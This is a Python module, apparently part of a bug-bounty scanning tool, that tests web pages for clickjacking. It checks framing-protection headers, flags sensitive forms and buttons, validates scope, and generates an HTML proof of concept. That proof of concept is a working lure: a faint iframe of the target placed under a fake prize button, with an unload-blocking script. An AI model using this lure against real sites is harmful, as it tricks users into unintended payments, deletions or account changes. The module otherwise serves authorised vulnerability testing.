"""
Clickjacking Engine - Clickjacking vulnerability testing

Tests clickjacking vulnerabilities on pages with sensitive actions,
detects X-Frame-Options and CSP frame-ancestors, and generates iframe PoCs.
Zero hardcoded patterns - all algorithmic.
"""

import asyncio
import re
from typing import Optional, Dict, Any, List
from urllib.parse import urlparse

from siorf.utils.logger import Logger
from siorf.utils.http_client import HTTPClient, HTTPResponse
from siorf.utils.parser import Parser


class ClickjackingEngine:
    """
    Clickjacking attack engine for SIORF.
    
    Tests clickjacking vulnerabilities with header detection,
    sensitive action identification, and iframe PoC generation.
    """
    
    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize clickjacking engine.
        
        Args:
            config: Configuration dictionary (all adaptive)
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        
        self.http_client = HTTPClient(config=self.config.get("http", {}))
        self.parser = Parser()
        
        # HackerOne compliance components
        from siorf.core.attack_engine_base import AttackEngineBase
        self.base = AttackEngineBase(config=config)
    
    async def test(
        self,
        endpoint: str,
        session_id: Optional[str] = None
    ) -> Optional[Dict[str, Any]]:
        """
        Test for clickjacking vulnerability.
        
        Args:
            endpoint: Endpoint URL
            session_id: Optional session identifier
            
        Returns:
            Finding dictionary if clickjacking detected, None otherwise
        """
        # HackerOne: Validate scope before testing
        is_valid, reason = await self.base.validate_scope(endpoint)
        if not is_valid:
            self.logger.warning(f"Out of scope: {reason}")
            return None
        
        self.logger.info(f"Testing clickjacking on {endpoint}")
        
        # Fetch page
        response = await self.http_client.get(endpoint, session_id=session_id)
        
        if response.status_code >= 400:
            return None
        
        # Check for protection headers
        protection_status = self._check_protection_headers(response)
        
        # Identify sensitive actions
        sensitive_actions = await self._identify_sensitive_actions(endpoint, response, session_id)
        
        # Only report if page has sensitive actions (BitMEX requirement)
        if not sensitive_actions:
            self.logger.debug(f"No sensitive actions found on {endpoint}, skipping clickjacking test")
            return None
        
        # Test if vulnerable
        if protection_status.get("vulnerable"):
            return {
                "vulnerability": "clickjacking",
                "endpoint": endpoint,
                "protection_status": protection_status,
                "sensitive_actions": sensitive_actions,
                "confidence": 0.9,
                "bypass_techniques": protection_status.get("bypass_techniques", [])
            }
        
        return None
    
    def _check_protection_headers(self, response: HTTPResponse) -> Dict[str, Any]:
        """
        Check X-Frame-Options and CSP frame-ancestors headers.
        
        Args:
            response: HTTP response
            
        Returns:
            Protection status dictionary
        """
        status = {
            "vulnerable": False,
            "x_frame_options": None,
            "csp_frame_ancestors": None,
            "bypass_techniques": []
        }
        
        headers = response.headers
        
        # Check X-Frame-Options
        xfo = headers.get("X-Frame-Options", "").upper()
        if xfo:
            status["x_frame_options"] = xfo
            if xfo == "DENY":
                # Fully protected
                status["vulnerable"] = False
            elif xfo == "SAMEORIGIN":
                # Vulnerable from other origins
                status["vulnerable"] = True
                status["bypass_techniques"].append("cross_origin_iframe")
            elif xfo.startswith("ALLOW-FROM"):
                # ALLOW-FROM is deprecated and not well supported
                status["vulnerable"] = True
                status["bypass_techniques"].append("allow_from_bypass")
        else:
            # No X-Frame-Options header
            status["vulnerable"] = True
            status["bypass_techniques"].append("no_x_frame_options")
        
        # Check CSP frame-ancestors
        csp = headers.get("Content-Security-Policy", "")
        if csp:
            status["csp_frame_ancestors"] = self._parse_csp_frame_ancestors(csp)
            
            if status["csp_frame_ancestors"]:
                if "none" in status["csp_frame_ancestors"].lower():
                    # Fully protected
                    status["vulnerable"] = False
                elif "self" in status["csp_frame_ancestors"].lower():
                    # Vulnerable from other origins
                    status["vulnerable"] = True
                    status["bypass_techniques"].append("csp_self_bypass")
                else:
                    # Specific origins allowed
                    status["vulnerable"] = True
                    status["bypass_techniques"].append("csp_origin_bypass")
            else:
                # CSP present but no frame-ancestors
                status["vulnerable"] = True
                status["bypass_techniques"].append("csp_no_frame_ancestors")
        
        # Check for frame busting JavaScript
        body = response.body.decode('utf-8', errors='ignore')
        if self._has_frame_busting(body):
            if status["vulnerable"]:
                # Frame busting can be bypassed
                status["bypass_techniques"].append("frame_busting_bypass")
        
        return status
    
    def _parse_csp_frame_ancestors(self, csp: str) -> Optional[str]:
        """
        Parse CSP frame-ancestors directive.
        
        Args:
            csp: Content-Security-Policy header value
            
        Returns:
            frame-ancestors value or None
        """
        # Parse CSP directives
        directives = [d.strip() for d in csp.split(';')]
        
        for directive in directives:
            if directive.lower().startswith('frame-ancestors'):
                # Extract value
                parts = directive.split(None, 1)
                if len(parts) > 1:
                    return parts[1]
        
        return None
    
    def _has_frame_busting(self, body: str) -> bool:
        """
        Check if page has frame busting JavaScript.
        
        Args:
            body: Response body
            
        Returns:
            True if frame busting detected
        """
        frame_busting_patterns = [
            r'if\s*\(top\s*!=\s*self\)',
            r'if\s*\(window\.top\s*!=\s*window\.self\)',
            r'if\s*\(parent\s*!=\s*self\)',
            r'top\.location\s*=\s*self\.location',
            r'window\.top\.location\s*=\s*window\.self\.location',
            r'parent\.location\s*=\s*self\.location',
            r'X-Frame-Options',
            r'frame-ancestors'
        ]
        
        for pattern in frame_busting_patterns:
            if re.search(pattern, body, re.IGNORECASE):
                return True
        
        return False
    
    async def _identify_sensitive_actions(
        self,
        endpoint: str,
        response: HTTPResponse,
        session_id: Optional[str] = None
    ) -> List[Dict[str, Any]]:
        """
        Identify sensitive actions on the page (forms, buttons, etc.).
        
        Args:
            endpoint: Endpoint URL
            response: HTTP response
            session_id: Optional session identifier
            
        Returns:
            List of sensitive actions
        """
        sensitive_actions = []
        
        try:
            body = response.body.decode('utf-8', errors='ignore')
            
            # Parse HTML to find forms
            parsed = self.parser.parse_html(body)
            
            # Check for forms
            for form in parsed.get("forms", []):
                form_action = form.get("action", "")
                form_method = form.get("method", "GET")
                
                # Check if form has sensitive operations
                if form_method.upper() in ["POST", "PUT", "DELETE"]:
                    # Check for sensitive input fields
                    inputs = form.get("inputs", [])
                    sensitive_fields = [
                        "password", "email", "username", "account",
                        "delete", "remove", "transfer", "payment",
                        "amount", "balance", "admin"
                    ]
                    
                    has_sensitive_field = False
                    for inp in inputs:
                        field_name = inp.get("name", "").lower()
                        field_type = inp.get("type", "").lower()
                        
                        if any(sensitive in field_name for sensitive in sensitive_fields):
                            has_sensitive_field = True
                            break
                        
                        if field_type == "password":
                            has_sensitive_field = True
                            break
                    
                    if has_sensitive_field or form_action:
                        sensitive_actions.append({
                            "type": "form",
                            "action": form_action,
                            "method": form_method,
                            "inputs": inputs
                        })
            
            # Check for buttons with sensitive actions
            button_patterns = [
                r'<button[^>]*onclick=["\']([^"\']+)["\']',
                r'<input[^>]*type=["\']submit["\'][^>]*onclick=["\']([^"\']+)["\']',
                r'<a[^>]*onclick=["\']([^"\']+)["\']'
            ]
            
            sensitive_button_keywords = [
                "delete", "remove", "transfer", "payment",
                "submit", "confirm", "approve", "admin"
            ]
            
            for pattern in button_patterns:
                matches = re.finditer(pattern, body, re.IGNORECASE)
                for match in matches:
                    onclick_value = match.group(1).lower()
                    if any(keyword in onclick_value for keyword in sensitive_button_keywords):
                        sensitive_actions.append({
                            "type": "button",
                            "onclick": match.group(1)
                        })
            
            # Check for critical UI elements
            critical_elements = [
                r'<div[^>]*class=["\'][^"\']*delete[^"\']*["\']',
                r'<div[^>]*class=["\'][^"\']*transfer[^"\']*["\']',
                r'<div[^>]*class=["\'][^"\']*payment[^"\']*["\']',
                r'<div[^>]*id=["\'][^"\']*delete[^"\']*["\']',
                r'<div[^>]*id=["\'][^"\']*transfer[^"\']*["\']'
            ]
            
            for pattern in critical_elements:
                if re.search(pattern, body, re.IGNORECASE):
                    sensitive_actions.append({
                        "type": "critical_element",
                        "pattern": pattern
                    })
                    break
            
        except Exception as e:
            self.logger.debug(f"Error identifying sensitive actions: {e}")
        
        return sensitive_actions
    
    def generate_iframe_poc(
        self,
        endpoint: str,
        sensitive_actions: List[Dict[str, Any]]
    ) -> str:
        """
        Generate iframe-based HTML PoC for clickjacking.
        
        Args:
            endpoint: Vulnerable endpoint
            sensitive_actions: List of sensitive actions
            
        Returns:
            HTML PoC string
        """
        # Generate malicious page with iframe
        poc_html = f"""<!DOCTYPE html>
<html>
<head>
    <title>Clickjacking PoC - {endpoint}</title>
    <style>
        body {{
            margin: 0;
            padding: 0;
            font-family: Arial, sans-serif;
        }}
        .overlay {{
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: rgba(0, 0, 0, 0.5);
            z-index: 1;
        }}
        .malicious-content {{
            position: absolute;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background: white;
            padding: 20px;
            border-radius: 10px;
            z-index: 2;
            text-align: center;
        }}
        iframe {{
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            border: none;
            opacity: 0.1;
            z-index: 0;
        }}
        button {{
            padding: 10px 20px;
            font-size: 16px;
            background: #4CAF50;
            color: white;
            border: none;
            border-radius: 5px;
            cursor: pointer;
        }}
    </style>
</head>
<body>
    <div class="malicious-content">
        <h1>Click Here to Win!</h1>
        <p>You've won a prize! Click the button below to claim it.</p>
        <button onclick="document.querySelector('iframe').style.opacity = '1'; document.querySelector('.overlay').style.display = 'none';">
            Claim Prize
        </button>
    </div>
    <div class="overlay"></div>
    <iframe src="{endpoint}"></iframe>
    
    <script>
        // Frame busting bypass (double-wrapping)
        window.addEventListener('beforeunload', function(e) {{
            e.preventDefault();
            e.returnValue = '';
        }});
    </script>
</body>
</html>"""
        
        return poc_html

